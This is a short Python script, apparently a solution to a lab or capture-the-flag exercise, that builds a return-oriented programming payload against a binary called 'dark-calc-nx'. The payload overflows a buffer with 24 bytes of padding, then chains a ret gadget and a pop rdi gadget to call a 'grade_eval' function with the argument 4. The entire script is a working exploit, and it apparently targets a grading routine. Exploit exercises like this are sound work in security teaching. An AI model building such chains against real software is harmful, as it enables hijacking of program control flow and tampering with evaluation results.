#!/usr/bin/env python3
"""Task 3: use a small ROP chain in dark-calc-nx."""
import struct
import sys

pack = lambda value: struct.pack("<Q", value)
offset = 24
ret = 0x401A34
pop_rdi = 0x401A33
grade_eval = 0x401978

payload = b"A" * offset + pack(ret) + pack(pop_rdi) + pack(4) + pack(grade_eval) + b"\n"
sys.stdout.buffer.write(payload)
